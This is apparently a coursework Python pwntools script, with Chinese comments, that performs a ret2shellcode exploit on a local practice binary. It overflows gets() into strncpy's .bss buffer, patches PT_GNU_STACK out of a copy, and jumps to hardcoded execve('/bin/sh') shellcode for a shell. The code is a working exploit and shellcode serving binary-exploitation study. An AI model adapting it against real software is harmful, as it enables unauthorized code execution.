#!/usr/bin/env python3
"""ret2shellcode：把 shellcode 写到可执行内存，再劫持控制流跳过去。

漏洞点
    main() 先 gets(buf)（溢出），随后 strncpy(buf2, buf, 0x64)；
    checksec：NX disabled / no canary / no PIE，buf2 = 0x0804a080。

利用思路
    payload 前段放 shellcode（gets 读入栈），strncpy 再把它复制到 .bss 的 buf2，
    返回地址覆盖成 buf2，ret 之后直接在 buf2 上执行。
    约束：strncpy 只复制 0x64 字节，shellcode 必须放最前且不能含 \\x00。

本机环境差异
    ret/ret2shellcode 带 PT_GNU_STACK(RWE)，内核因此不开启 READ_IMPLIES_EXEC，
    .bss 实际是 rw-p，直接跳到 buf2 会 SIGSEGV；课件中的老式二进制没有该段，
    .bss 才是 rwx。故默认在 .cache/ 生成一份「去掉 PT_GNU_STACK」的等价副本
    用于演示（原文件不动）；加 --raw 参数则直接攻击原文件，可复现崩溃。

运行：python src/exp_rop/ret2shellcode.py [--raw]
"""

import struct
import sys
from pathlib import Path

from pwn import asm, context, log, p32, process, shellcraft

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "ret2shellcode"
CACHE = ROOT / ".cache"

OFFSET = 0x70
BUF2 = 0x0804A080
MAX_COPY = 0x64              # main 中 strncpy 的长度参数
PT_GNU_STACK = 0x6474E551

# 23 字节的经典 execve("/bin/sh", 0, 0)，不含 \x00，作为 shellcraft 的兜底
CLASSIC = bytes.fromhex("31c050682f2f7368682f62696e89e3505389e1b00b31d2cd80")

context.arch = "i386"
context.log_level = "info"


def legacy_copy() -> Path:
    """生成一份去掉 PT_GNU_STACK 的副本，模拟课件里的老式链接产物。"""
    data = bytearray(BIN.read_bytes())
    phoff, = struct.unpack_from("<I", data, 0x1C)
    phentsize, phnum = struct.unpack_from("<HH", data, 0x2A)

    patched = False
    for i in range(phnum):
        off = phoff + i * phentsize
        (p_type,) = struct.unpack_from("<I", data, off)
        if p_type == PT_GNU_STACK:
            struct.pack_into("<I", data, off, 0)   # 改成 PT_NULL
            patched = True

    if not patched:
        return BIN

    CACHE.mkdir(exist_ok=True)
    dst = CACHE / "ret2shellcode.legacy"
    dst.write_bytes(data)
    dst.chmod(0o755)
    log.info("legacy 副本：%s（原文件未改动）", dst)
    return dst


def shellcode() -> bytes:
    sc = asm(shellcraft.i386.linux.sh())
    if b"\x00" in sc:            # strncpy 遇到 \x00 会截断
        sc = CLASSIC
    assert b"\x00" not in sc and len(sc) <= MAX_COPY
    return sc


def payload() -> bytes:
    return shellcode().ljust(OFFSET, b"\x90") + p32(BUF2)


def main() -> None:
    if "--raw" in sys.argv:
        log.warning("直接攻击原始 ret2shellcode：本机 .bss 为 rw-p，预期 SIGSEGV")
        binary = BIN
    else:
        binary = legacy_copy()

    p = process(str(binary))
    p.recvuntil(b"No system for you this time !!!\n")
    p.sendline(payload())
    p.interactive()


if __name__ == "__main__":
    main()
